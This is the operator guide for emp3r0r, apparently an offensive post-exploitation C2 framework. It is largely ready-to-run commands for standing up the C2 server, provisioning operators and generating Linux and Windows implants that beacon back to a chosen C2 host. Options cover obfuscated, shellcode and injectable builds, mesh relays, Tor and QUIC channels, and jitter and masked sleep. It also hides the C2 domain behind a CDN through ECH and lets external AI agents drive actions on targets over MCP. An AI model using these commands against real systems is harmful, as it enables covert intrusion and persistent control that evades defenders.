# Operator Guide

This guide covers the full emp3r0r deployment: building and starting the C2
server, installing the operator console on Linux or Windows, and generating
agent payloads. The console runs in a tmux session; see [TMUX.md](TMUX.md) for
every keybinding.

In short:

- [Build and start the C2 server](#1-c2-server) on a host with Docker or Podman.
- [Set up an operator machine](#2-operator-machine-setup) with the operator kit
  and the WireGuard credentials the server prints.
- [Generate agent payloads](#3-generate-agent-payloads) from the console.

The C2 server is a standalone deployment: it publishes random public ports, so
it is intentionally not containerized.

## 1. C2 server

### Build

Building emp3r0r requires Docker or Podman on the host; no local Go toolchain.

```bash
git clone --depth=1 https://github.com/jm33-m0/emp3r0r.git && cd emp3r0r
./install.py
```

`./install.py` builds the C2 and operator tools in a throwaway container and
prepares the operator kit. The kit ships the Go toolchain, garble, and the
editable `go_agent` source plus `build.py`; it does not prebuild the agent
matrix. `generate` compiles the requested agent on demand and enables only the
optional feature tags selected by its options.

Opt into more when you need it:

- `--full` and `--targets` still control any prebuilt fallback artifacts for a
  release kit; on-demand generation follows the payload request instead.
- `--agent-tags 'with_quic with_utls'` selects an exact set of optional tags
  for prebuilt release artifacts and for `generate`. `generate` derives tags
  from its selected features when the flag is omitted; pass it to override the
  set, or pass an empty value for the slim agent. `generate --list-agent-tags`
  prints the reference; see
  [Choosing the C2 transport and agent features](#choosing-the-c2-transport-and-agent-features).
- `--garble PATH` uses your own garble binary, for example a patched build with
  a different fingerprint, instead of the builder's vanilla garble.
- `--debug`, `--skip-build` and `--operator-image` control the rest of the
  build.

[Garble](https://github.com/burrowers/garble) obfuscates the Go agent builds but
introduces its own fingerprint. Pass `--disable-garble` to build faster, or
`--garble PATH` to substitute a custom build.

### Start

```bash
emp3r0r server --c2-hosts 1.2.3.4 --http-port 12345 --operator-port 13377 --operators alice bob carl
```

`--operators` names the operators provisioned on the first start. They are
persisted in `wg_config.json` and printed as a table. Names can be
comma-separated (`--operators alice,bob`), repeated
(`--operators alice --operators bob`) or positional after `server`. A single
integer is a count (`--operators 3` creates `operator-1` to `operator-3`),
and with no names the server creates one default operator.

Each operator gets its own WireGuard key and IP and is identified by that IP:
the operator service listens on the userspace WireGuard stack, so the peer
address is cryptokey-routed and cannot be spoofed. There is no separate operator
certificate or mTLS layer. On every later start the existing identities are kept
as-is; `--operators` is refused once `wg_config.json` exists, so a restart can
never regenerate (and invalidate) an operator's keys. To add operators without
touching the existing ones, use `--add-operator` with the same name syntax. To
start over, delete `wg_config.json` and restart.

```bash
# add two named operators to an existing deployment
emp3r0r server --c2-hosts 1.2.3.4 --add-operator dave erin
```

Names must be unique and free of control characters; they appear in the console
and the audit log.

> [!WARNING]
> Local services are reachable by all operators and the server over the
> WireGuard subnet. Firewall services that should not be exposed. The server
> prints this warning on startup.

### Multiple operators

Multiple operators can connect at the same time. Identity comes from the
provisioned WireGuard IP, not a client-supplied header, so each operator keeps
its own jobs, pivots, file streams and agent claims.

- One agent, one operator. `target <agent>` claims the agent. While claimed,
  other operators see the owner in the agent list (`Operator` column) and are
  refused with "Agent ... is operated by ...". The claim is released when the
  operator switches target, disconnects, or stops talking to the C2 for the
  operator idle timeout.
- Agent list. The `Operator` column shows who is on what agent.
- Owner-scoped work. SOCKS5 pivots, FTP uploads and WWW download relays belong
  to the operator that started them. Another operator cannot stop your pivot,
  hijack or unregister your stream, or list your pivots. An agent that fetches a
  file over the WWW route is served by the operator that currently owns it.
- Idle timeout. In multi-operator mode the server owns the idle policy; an
  operator request to change it is refused and audited. Set it in the server's
  config, not from the console.
- Adding operators. Run the server with `--add-operator <names>`; existing keys
  and IPs are preserved and only the new named rows are appended to
  `wg_config.json` and the printed table. `--operators` is for the first run
  only.

### Operator audit log

The server appends every operator action to `~/.emp3r0r/operator_audit.log`
(mode `0600`), one timestamped line per event, naming the operator, its
WireGuard IP and public key, the action and the target:

```text
2026-10-11T04:02:15Z operator="alice" wg_ip="10.123.180.207" wg_pubkey="..." action="command" target="1a2b3c4d (uuid)" detail="ls -la"
```

Recorded actions include `connect`, `disconnect`, `claim` and `claim_denied`,
`command` and `command_denied`, `forget_agent` and `forget_agent_denied`,
`sign_agent`, `set_idle_timeout` and `set_idle_timeout_denied`, `ftp_register`
and `ftp_register_denied`, `socks5_start` and `socks5_start_denied`, and
`resume`. The log is append-only; rotate or archive it as needed.

### Upgrades and the MagicString

The `MagicString` is the static pre-shared key the agent uses for check-in.
Every build embeds the value configured by the builder, so upgrading does not
orphan already-deployed agents. The builder owns this: on the build host it
keeps the value in `~/.emp3r0r/magic_string` (mode `0600`) and reuses it on every
later build. `install.py` passes that value into the builder container, and
`core/build.py` embeds it with `-ldflags`. Go code only consumes the embedded
value; there is no runtime configuration.

- The first build generates a random value and stores it.
- Later builds reuse the stored value automatically, with no flag.
- `--magic-string VALUE` (or `EMP3R0R_MAGIC_STRING`) sets the value and persists
  it, so later builds can omit it and still reuse the same key:

```bash
./install.py --magic-string '<value from an existing deployment>'
# or, when running the builder directly:
python3 core/build.py --install --dynamic-agents --magic-string '<value>'
```

`~/.emp3r0r/magic_string` is a secret: treat it like `wg_config.json`, keep it
out of version control, and back it up. Losing it means the next build mints
agents that cannot talk to the running C2.

## 2. Operator machine setup

The build produced `core/emp3r0r-operator-kit.tar.zst`. Copy that archive to the
operator machine, then follow one of the two paths below.

### Linux (native)

```bash
tar --zstd -xpf emp3r0r-operator-kit.tar.zst
cd ./emp3r0r-operator-kit && ./install.py
```

Connect with the WireGuard credentials the server printed:

```bash
emp3r0r client --operator-port 13377 --server-wg-key '<SERVER_WG_KEY>' --server-wg-ip '<SERVER_WG_IP>' --operator-wg-ip '<OPERATOR_WG_IP>' --operator-wg-key '<OPERATOR_WG_KEY>' --c2-host 1.2.3.4
```

### Windows (container)

`install.py` is Linux-only. To use the Windows container, run
`./install.py --operator-image` on the build host; it builds the operator image
and exports it to `core/emp3r0r-operator-image.tar.zst`.

1. Move the image to the operator machine. On the build host, after
   `./install.py`:

   ```bash
   ls core/emp3r0r-operator-image.tar.zst
   ```

   Copy that `.tar.zst` over however you like (scp, USB, ...), then load it on
   the operator machine:

   ```powershell
   docker load -i "emp3r0r-operator-image.tar.zst"
   ```

2. Run the console. Everything (the console, its panes and any shell you open)
   lives inside the container's tmux session. Pass the full `emp3r0r` command:
   the image has no entrypoint, so `docker run IMAGE emp3r0r ...` works exactly
   like running it on the host:

   ```powershell
   docker run -it --rm -v emp3r0r-operator:/root/.emp3r0r emp3r0r-operator:latest emp3r0r client --operator-port 13377 --server-wg-key '<SERVER_WG_KEY>' --server-wg-ip '<SERVER_WG_IP>' --operator-wg-ip '<OPERATOR_WG_IP>' --operator-wg-key '<OPERATOR_WG_KEY>' --c2-host 1.2.3.4
   ```

- `-it` is required: the client always starts a tmux session and needs a TTY to
  attach. Windows Terminal renders it like any other console.
- The named volume keeps the operator workspace (`~/.emp3r0r`: WireGuard keys,
  generated payloads, logs) across `--rm` runs.
- The container runs as root, so drop `sudo` from any hint the console prints.
- The image is only tagged `latest`; tag the imported image however you like.

If the image was not exported (for example you did not pass `--operator-image`),
you can build it on any Docker host from the kit instead:

```bash
tar --zstd -xpf emp3r0r-operator-kit.tar.zst
cd emp3r0r-operator-kit
docker build -t emp3r0r-operator:latest .
docker save -o emp3r0r-operator-image.tar emp3r0r-operator:latest
zstd -T0 -3 -f emp3r0r-operator-image.tar -o emp3r0r-operator-image.tar.zst
rm -f emp3r0r-operator-image.tar
```

### Container capabilities

The default container run needs no extra privileges: the client's WireGuard runs
entirely in userspace.

#### tun2socks

`tun2socks` creates a kernel TUN device and installs routes, so the container
needs `CAP_NET_ADMIN` and access to `/dev/net/tun`:

```powershell
docker run -it --rm --cap-add NET_ADMIN --device /dev/net/tun -v emp3r0r-operator:/root/.emp3r0r emp3r0r-operator:latest emp3r0r client ...
```

If Docker Desktop's Linux VM does not expose `/dev/net/tun`, run the operator
natively or start the container with `--privileged`.

#### proxy-ns

`proxy-ns` runs each command in its own network namespace with a TUN device and
fake DNS, so it needs several powerful capabilities (`cap_sys_admin`,
`cap_net_admin`, ...). It is unlikely to work in a container without being
privileged:

```powershell
docker run -it --rm --privileged -v emp3r0r-operator:/root/.emp3r0r emp3r0r-operator:latest emp3r0r client ...
```

`--privileged` is a large grant. Prefer the native Linux install for
`proxy-ns`, or use the built-in SOCKS5 pivot without it.

### Workspace

The operator workspace is `~/.emp3r0r` (override with `EMP3R0R_WORKSPACE`). It
holds `emp3r0r.json`, the WireGuard keys, `file-get/` downloads, generated
payloads and `emp3r0r.log`. Mount it (or use a named volume) if you want this
state to survive container recreation.

Files installed under the prefix are root-owned and writable only by root.
Buildable modules are copied into the workspace, where they stay editable; an
existing workspace copy takes priority over the installed copy, so delete it to
pick up a newly installed version.

## 3. Generate agent payloads

Inside the operator console:

```bash
# Direct C2 agent
generate --type linux_executable --arch amd64 --cc your.domain.com

# Mesh gateway agent (also reachable from the C2 directly)
generate --type linux_executable --arch amd64 --cc your.domain.com --p2p --direct-c2 --p2p-transport mtls

# Mesh intermediate peer (relays for other agents)
generate --type linux_executable --arch amd64 --cc your.domain.com --p2p --p2p-transport mtls --peers 1.2.3.4

# Windows mesh peer over SMB named pipes (local \\.\pipe, cross-host \\host\pipe),
# AES-GCM framed like the other transports
# (requires the Windows SMB stack / logon session to reach the peer)
generate --type windows_executable --arch amd64 --cc your.domain.com --p2p --p2p-transport smb

# Exact feature set instead of deriving it from the transport flags
generate --type linux_executable --arch amd64 --cc your.domain.com --agent-tags 'with_quic with_utls'

# Self-destruct deadline; omit for 60 days from build, or pass none to disable
generate --type linux_executable --arch amd64 --cc your.domain.com --kill-date 2030-01-02
```

Generated payloads use feature-based names instead of timestamps, so the
filename describes what is inside it and two builds with different
configuration cannot overwrite each other by accident. The filename ends in a
short random ID so even two builds with identical configuration stay distinct.

The Go agent name follows
`agent_<os>_<arch>_<kind>_<channel>_<mesh>_<features>_<host>_<port>_<id>`;
features such as `ncsi`, `stager`, `persistent-router`, `doh`, `ech`,
`proxy`, poll/jitter, mesh relay/gossip ports and bootstrap peer count
are added when enabled. The C agent uses the `c_agent_linux_...` prefix.

### Native C agent

The native C agent targets Linux and Windows. It has its own `generate_c` command, built on demand from `core/c_agent` with a per-build config key (the `MagicString` remains the check-in PSK). `--type` selects the target type (OS and libc ABI) rather than a Go payload type, and `--arch` selects a C toolchain target:

```bash
generate_c --type linux_glibc --arch amd64 --cc your.domain.com
generate_c --cc your.domain.com --crypto mbedtls --gzip none
# transports: http_raw (default, self-contained plain HTTP), libcurl,
# libssl (raw TCP + TLS), tor (custom SOCKS5 transport), winhttp (Windows native HTTP/TLS)
generate_c --cc your.domain.com --transport libcurl
generate_c --cc your.domain.com --transport libssl
generate_c --type windows_gnu --cc https://your.domain.com --transport winhttp
generate_c --cc abcdefghijklmnop.onion:80 --type linux_glibc --transport tor --transport-option socks5=127.0.0.1:9050
# resolve the C2 host over DNS-over-HTTPS
generate_c --cc your.domain.com --doh https://1.1.1.1/dns-query
# glibc defaults: GLIBC_VERSION=2.17 and DYNLOAD_MODE=auto for both old and new hosts
generate_c --type linux_glibc --arch amd64 --cc your.domain.com
# musl target (Alpine and other musl hosts); dynload follows the library
generate_c --type linux_musl --arch arm64 --cc your.domain.com
# artifact formats: exe (default), so (dlopen/injection), shellcode (malasada PIC)
# shellcode builds the shared object and runs the editable malasada producer
generate_c --cc your.domain.com --format so
generate_c --cc your.domain.com --format shellcode
# Windows Crystal Palace PICO; --spec overrides the editable default pico/agent.spec
generate_c --type windows_gnu --arch amd64 --cc your.domain.com --format pico
generate_c --type windows_gnu --arch amd64 --cc your.domain.com --format pico --spec /path/to/custom.spec
# beacon cadence: awake poll window and self-reported offline grace
generate_c --cc your.domain.com --interval 60 --jitter 50 --poll-window 5 --offline-grace 0
generate_c --cc your.domain.com --kill-date 2030-01-02
```

`--poll-window` is how long the agent waits for queued work after its hello
before it closes the tunnel and enters masked sleep. `--interval` is the base
sleep and `--jitter` the percentage spread; the first check-in waits a random
part of one jitter window, and consecutive transport failures double the wait
(capped at 24 hours) until a check-in succeeds. `--offline-grace` is the
deadline the agent reports for keeping its last-seen record after a disconnect;
zero derives `interval + poll window + interval/2`. The C2 keeps the record
until that per-agent deadline, so the operator list shows the real last-seen
time instead of treating sleep as death. `--kill-date` accepts an RFC3339
timestamp, `YYYY-MM-DD`, Unix seconds, or `none`; omitting it gives a 60-day
lifetime from the build, and `none` disables the deadline. A `shellcode`
artifact is marked
stager-run; pass it to the `stager_linux` module as `agent-pic` to embed it and
compile out the downloader; `module_help stager_linux` lists the formats and
embedding options.

Available `--type`: `linux_glibc`, `linux_musl`, `windows_gnu`. Available
`--arch`: `amd64`, `386`, `arm`, `arm64`, `riscv64` on Linux and `amd64`,
`386`, `arm64` on Windows. `riscv64` requires `--type linux_musl`;
`--format shellcode` requires `amd64` and `linux_glibc`. Available
`--transport`: `http_raw` (default, plain HTTP, no external libraries),
`winhttp` (Windows native HTTP/TLS; the only TLS transport for a Windows C
agent), `libcurl` (Linux HTTP/HTTPS), `libssl` (Linux plain HTTP plus HTTPS),
`tor` (Linux custom SOCKS5 transport), or a custom `transport_<name>.c`. A
Windows C agent accepts only `http_raw` and `winhttp`; its crypto is always
vendored mbedTLS. `--doh` resolves the C2 host over DNS-over-HTTPS (libcurl
uses native DoH; `http_raw`/`libssl` use a runtime-loaded libcurl DoH client;
`winhttp` uses the Windows resolver). The malleable HTTP profile is configured
in `emp3r0r.json` under `malleable_c2`; an incomplete profile is replaced with a
complete random one when an agent is generated. The same profile applies to
every HTTP transport.

Output: `c_agent_linux_<arch>_<format>_<libc>_<transport>_<crypto>_<gzip>_<dynload>_..._<host>_<port>_<id>`.
The extension is `.so` for `--format so` and `.bin` for `--format shellcode`.

Mesh nodes may run different transports. Each agent advertises the transport and
port its relay listens on, and dialers always use the peer's advertised
transport, so a mixed mesh (for example Windows SMB nodes alongside Linux mTLS
nodes) routes through a peer that shares a usable transport instead of assuming
everyone runs the local default. `smb` is only accepted for Windows payloads;
kcp/mtls work everywhere. KCP is mesh-only; it is not a C2 channel.

### Choosing the C2 transport and agent features

Optional agent subsystems are opt-in with `with_*` Go build tags. `generate`
maps the selected features to tags and builds the agent on demand; an agent with
no optional features is slim (plain HTTP polling with `crypto/tls`). Pass
`--agent-tags` to set the exact feature set instead, or `generate
--list-agent-tags` to print the reference. An explicit set must still satisfy
the selected transport: `--c2-channel-mode quic` needs `with_quic`, `h2conn`
needs `with_h2conn`, `tor` needs `with_transport_tor`, `--p2p` needs
`with_mesh`, KCP needs `with_kcp` as well, and a DoH/ECH server needs the
matching tags. The generator rejects a set that would compile without the
configured dialer. The installer can still build
prebuilt release artifacts for `--full`/`--targets`, where `--agent-tags`
selects their exact feature set. `install.py --list-agent-tags` prints the same
reference.

| Scenario                              | Build tags                                                                                                   |
| ------------------------------------- | ------------------------------------------------------------------------------------------------------------ |
| Smallest agent, least strings         | default (no tags)                                                                                            |
| Randomized TLS fingerprint (uTLS)     | `with_utls`                                                                                                  |
| HTTP/2 streaming C2                   | `with_h2conn`                                                                                                |
| QUIC C2 with the per-build static key | `with_quic`                                                                                                  |
| ECH behind an ECH-capable CDN         | `with_doh with_ech with_utls`                                                                                |
| P2P mesh (relay + gossip)             | `with_mesh with_kcp`                                                                                         |
| Tor custom transport (reference)      | `with_transport_tor`                                                                                         |
| Everything (built-in features)        | `with_mesh with_kcp with_h2conn with_quic with_utls with_doh with_ech with_netlink with_uring` |

Custom transports are not part of the full build. Add their tag explicitly, for
example `--agent-tags 'with_transport_tor'`.

CDN fronting is not a build-time choice: every CDN fronts plain HTTP(S), so set
`--cc` to the CDN hostname and use the default `http_poll` transport (`with_h2conn`
for HTTP/2). A custom wire is a build-time agent transport plus a local bridge
process; see [Custom transports](./CUSTOM_C2.md).

Examples:

```bash
# Prebuild release artifacts with only the QUIC channel and uTLS
install.py --prebuilt-agents --agent-tags 'with_quic with_utls'

# Prebuild a full mesh node that also speaks QUIC
install.py --prebuilt-agents --agent-tags 'with_mesh with_kcp with_quic with_utls'
```

Each C2 transport is selected per agent with `generate --c2-channel-mode`:
`http_poll` (plain HTTP polling, always available), `h2conn` (HTTP/2 duplex, needs
`with_h2conn`), or `quic` (needs `with_quic`). The runtime HTTP transport uses
`crypto/tls` unless the agent was built with `with_utls`. C2 server binaries are
always built with every built-in tag and start every compiled listener
(`http_poll`, `h2conn`, `quic`, and external bridges) automatically, so a single
server can serve every agent flavour. `c2_channel_mode` only selects the default
used for generated agents; it does not disable the other listeners.

### Custom transports

Any wire outside the built-in HTTP, HTTP/2, and QUIC channels uses an agent
dialer plus a local bridge process on the C2 host. The bridge can be written in
any language and connects to the running C2 over `bridge_socket`, so adding or
changing a transport does not restart the C2.

Tor is the reference custom transport. See
[Custom transports](./CUSTOM_C2.md) for the Tor quick start, the agent dialer
API, the bridge contract, and the configuration reference.

The TLS listener on the C2 port is a frontend: it terminates TLS once and routes
requests by the malleable http_poll session header to the polling backend, and
sessionless `POST` streams to h2conn. This means `http_poll` can use HTTPS either
directly against the C2 TLS port or through an nginx/CDN that terminates TLS.
For a TLS-terminating front proxy, pass an explicit URL to `generate --cc`
(for example `--cc https://front.example.com`); the scheme is preserved and the
agent negotiates TLS transparently. If the name is not covered by the C2 TLS
certificate, generation asks the server to add it to the certificate and reload
the certificate used by new TLS/QUIC handshakes.

### Port summary

| Listener                            | Transport                              |
| ----------------------------------- | -------------------------------------- |
| `cc_http_port` / `CCHTTPPort` (TCP) | plain HTTP `http_poll`                 |
| `CCH2Port` (TCP)                    | TLS frontend: `h2conn` and `http_poll` |
| `CCH2Port` (UDP)                    | QUIC                                   |
| `bridge_socket` (Unix)              | external custom transports             |

### QUIC transport

The QUIC channel is a byte stream over UDP whose datagrams are obfuscated with a
static key derived from the build's `MagicString`, so a passive observer cannot
read the QUIC Initial/ClientHello. Because the static key is custom, agent and
C2 must share the same build batch. To instead speak stock QUIC (for example to
blend with, or reach, HTTP/3 endpoints), generate the agent with
`--quic-standard-key`; this records `quic_standard_key: true` in
`emp3r0r.json`, and the QUIC listener must be restarted to pick it up. QUIC is
UDP-only: it does not use `--proxy`, and it does not ride the P2P mesh.

```bash
# Agent that speaks the custom-key QUIC C2 transport
generate --type linux_executable --arch amd64 --cc c2.example.com --c2-channel-mode quic

# Same, but stock QUIC (HTTP/3-interoperable)
generate --type linux_executable --arch amd64 --cc c2.example.com --c2-channel-mode quic --quic-standard-key
```

The C2 is always built with every feature tag, so its QUIC listener is always
available and starts automatically; there is no need to set
`"c2_channel_mode": "quic"` on the server. Make sure the server's
`quic_standard_key` setting matches the agent build (custom-key by default,
stock QUIC when the agent was generated with `--quic-standard-key`), then
restart the server after changing it.

### Hiding the C2 name behind a CDN (ECH)

When the C2's TLS is terminated by an ECH-capable CDN edge (for example
Cloudflare), pass `--doh` and `--ech <c2-domain>` so the agent fetches the
domain's HTTPS RR and encrypts the inner SNI:

```bash
generate --type linux_executable --arch amd64 --cc c2.example.com --doh https://1.1.1.1/dns-query --ech c2.example.com
```

`--ech` reads the ECHConfigList from the domain's HTTPS RR, so it requires DoH.
The CDN edge holds the ECH key, and a network observer then sees only the ECH
public name rather than `c2.example.com`. ECH is mandatory once configured: an
endpoint that does not support it rejects the handshake, so omit `--ech` unless
the C2 really is behind an ECH-capable CDN.

This is the normal CDN path: the CDN terminates HTTPS and forwards HTTP to the
C2, so no special transport is needed. For a transport that is not HTTP, see
[Custom transports](./CUSTOM_C2.md).

## Runtime controls

`sleep --interval <seconds> [--jitter <percent>]` retunes the selected agent's
beacon cadence without reconnecting it. The interval is the upper bound of one
sleep cycle; jitter is the percentage removed at random each cycle. Values are
bounded to 1-86400 seconds and 0-100 percent. The change is live only, so a
restart restores the compiled profile. The same operation is exposed to MCP as
`set_sleep`.

Remote path completion is disabled by default: completing `ls`, `cat`, `get`,
`put`, or another remote path would otherwise run `!ls_dir` on every keystroke
and leave a directory-listing trail. Set `EMP3R0R_REMOTE_COMPLETION=1` in
`operator.env` or the environment to enable it explicitly.

## MCP server

`emp3r0r mcp` serves the operator surface over the Model Context Protocol, so
an external agent such as Claude Code or Codex can inspect modules and targets,
run screened actions, and read job output. Tool help is served over MCP; see
[MCP.md](MCP.md) for server development.

## tmux console

The console, every shell it opens, and every pane run under one tmux session.
The prefix is <kbd>Ctrl</kbd>+<kbd>x</kbd> (the default <kbd>Ctrl</kbd>+<kbd>b</kbd>
is unbound). A few keys worth memorising right away:

| Keys                                                                             | Action                                                  |
| -------------------------------------------------------------------------------- | ------------------------------------------------------- |
| <kbd>Ctrl</kbd>+<kbd>x</kbd> <kbd>c</kbd>                                        | new window                                              |
| <kbd>Ctrl</kbd>+<kbd>x</kbd> <kbd>z</kbd>                                        | zoom / maximize the current pane                        |
| <kbd>Ctrl</kbd>+<kbd>x</kbd> <kbd>_</kbd> / <kbd>-</kbd>                         | split top/bottom / left/right                           |
| <kbd>Ctrl</kbd>+<kbd>x</kbd> <kbd>h</kbd>/<kbd>j</kbd>/<kbd>k</kbd>/<kbd>l</kbd> | move between panes                                      |
| <kbd>Ctrl</kbd>+<kbd>x</kbd> <kbd>x</kbd> / <kbd>&amp;</kbd>                     | kill pane / window                                      |
| <kbd>Shift</kbd>+drag                                                            | select with the terminal, i.e. copy to the OS clipboard |
| <kbd>Ctrl</kbd>+<kbd>x</kbd> <kbd>?</kbd>                                        | list every key binding                                  |

The full reference -- mouse and clipboard, all window/pane/session keys, copy
mode, and everything this config changes versus stock tmux -- is in
[TMUX.md](TMUX.md). Reload an edited config with
`tmux source-file /usr/local/lib/emp3r0r/tmux/.tmux.conf`.
